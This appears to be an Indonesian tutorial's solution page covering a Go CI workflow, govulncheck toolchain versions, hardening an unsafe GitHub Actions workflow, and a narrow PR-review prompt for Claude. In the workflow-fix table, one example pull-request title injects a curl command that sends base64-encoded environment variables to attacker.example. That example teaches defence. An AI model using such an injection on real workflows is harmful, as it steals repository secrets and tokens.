# 32. Claude di GitHub — Solusi PR

File solusinya ada di `exercises/32/homework/solutions/`.

## Soal 1 — Jelaskan workflow CI

**Contoh solusi.** Workflow ini berjalan pada push ke `main` dan pada pull
request, dengan token yang hanya bisa membaca. Ia melakukan checkout kode,
memasang patch release Go 1.26 terbaru, dan menjalankan empat pemeriksaan
berurutan; yang pertama gagal menghentikan job.

Pull request dengan file `.go` yang belum diformat gagal di
**Formatting**, pemeriksaan pertama. `gofmt -l .` mencetak nama file yang
akan diubahnya, dan `test -z` gagal karena output itu tidak kosong.
Dijalankan secara lokal, dengan spasi nyasar di `handlers.go`:

    handlers.go
    exit=1

Di log Actions, step itu menampilkan `handlers.go` lalu kegagalan perintah
`test` dengan exit code 1. Vet, Test, dan Known vulnerabilities tidak
berjalan, jadi kesalahan format bisa menyembunyikan test yang gagal
sampai format-nya diperbaiki. Jalankan `gofmt -w .` lalu push lagi. Hook
PostToolUse di [Bab 33](33-extending-claude-code.html) menjalankan `gofmt`
setelah setiap edit yang dibuat Claude, jadi hal ini tidak terjadi sejak
awal.

**Kesalahan umum.** Mengira `permissions: contents: read` mencegah
`go test` menulis file. Permission itu membatasi token GitHub, bukan file
system runner.

## Soal 2 — Toolchain

**Cara berpikirnya.** `govulncheck` memeriksa standard library dari versi
Go yang menjalankannya, dan module di `go.mod`. Module-nya sama di lokal
dan di CI. Versi Go-nya tidak: `go.mod` menulis `go 1.26.0`, yang
merupakan versi *minimum*, dan setiap mesin memakai 1.26 (atau lebih baru)
apa pun yang terpasang di sana. CI memakai `"1.26.x"` dengan
`check-latest: true`: patch terbaru. Laptop yang belum diperbarui
tertinggal.

**Contoh solusi.** Buat run lokal memakai toolchain terkini:

```bash
go version
GOTOOLCHAIN=go1.26.12 go run golang.org/x/vuln/cmd/govulncheck@v1.11.0 ./...
```

Output di mesin yang dipakai untuk buku ini:

    go version go1.26.8 linux/amd64
    No vulnerabilities found.

Lalu perbarui Go yang terpasang, supaya binary yang kamu build untuk
release juga memakainya. Ganti `go1.26.12` dengan patch release terbaru
saat kamu membaca ini.

Menambahkan baris `toolchain go1.26.12` ke `go.mod` juga bisa, dan itu
pilihan yang wajar untuk sebuah tim. Soalnya meminta untuk tidak mengubah
`go.mod`, dan itu keputusan untuk proyek, bukan perbaikan untuk satu
mesin.

## Soal 3 — Perbaiki workflow ini

**Contoh solusi.** Masalah di `03-fix-this.yml`:

| Baris | Masalah | Yang bisa dilakukan penyerang |
|---|---|---|
| `on: pull_request_target` | Berjalan dalam context repository dasar, dengan secret-nya dan token tulis, juga untuk pull request dari fork | Semua di bawahnya berjalan dengan hak itu |
| `checkout` dengan `ref: ...head.sha` | Melakukan checkout kode pull request | Digabung dengan baris di atas: kode orang asing berjalan dengan secret-mu |
| `go test ./...` | Menjalankan kode itu | File test di pull request bisa membaca `DEPLOY_KEY` dari environment sebuah step, atau token-nya, lalu mengirimnya ke mana saja |
| `echo "... ${{ secrets.DEPLOY_KEY }}"` | Menulis secret ke log | Penyamaran hanya mencakup nilai persisnya; siapa pun dengan akses baca ke log tinggal satu transformasi lagi untuk mendapatkannya. Test sama sekali tidak butuh deploy key |
| `echo "Testing ${{ github.event.pull_request.title }}"` | Judulnya ditempel ke shell script sebelum dijalankan | Judul seperti `x"; curl https://attacker.example/$(env | base64 -w0) #` menjalankan sebuah perintah: script injection |
| tidak ada `permissions:` | Token mendapat hak default repository | Kerusakan lebih besar dari semua yang di atas |

Versi yang aman, `exercises/32/homework/solutions/03-fix-this.yml`:

- memakai `pull_request`, yang menjalankan kode dari fork tanpa secret dan
  dengan token read-only;
- melakukan checkout ref default dari event-nya, tanpa `ref:`;
- men-set `permissions: contents: read`;
- menghapus deploy key, yang tidak punya tempat di job test;
- meneruskan judul lewat environment variable, sehingga shell melihatnya
  sebagai data:

```yaml
      - name: Show the pull request title
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: echo "Testing $TITLE"
```

**Kesalahan umum.** Memperbaiki trigger-nya tetapi mempertahankan `${{ }}`
di baris `run:`. Script injection juga bekerja dengan `pull_request`; ia
berjalan tanpa secret, tetapi tetap berjalan.

## Tantangan — Prompt review

Salah satu prompt yang mungkin:

```text
Review pull request #N against the "Rules" section of CLAUDE.md only.
For each rule, check the diff of this pull request (not the whole
repository). For every rule the diff breaks, write one finding: the rule,
file:line, the code that breaks it, and the smallest change that would
follow it. Do not report anything that is not a broken rule, including
style, naming or possible improvements. If no rule is broken, write
exactly "No rule broken." Post the result as one comment.
```

Kenapa yang sempit lebih baik: "review this PR" yang luas memberi daftar
yang mencampur masalah nyata dengan preferensi, dan panjangnya berubah
dari run ke run. Setelah beberapa review seperti itu orang berhenti
membacanya. Review yang dibatasi pada aturan tertulis memberi temuan yang
mudah diperiksa (aturannya ada di `CLAUDE.md`, barisnya ada di diff) dan
hasil kosong yang punya arti. Review kebenaran dan keamanan adalah job
terpisah dengan prompt-nya sendiri.
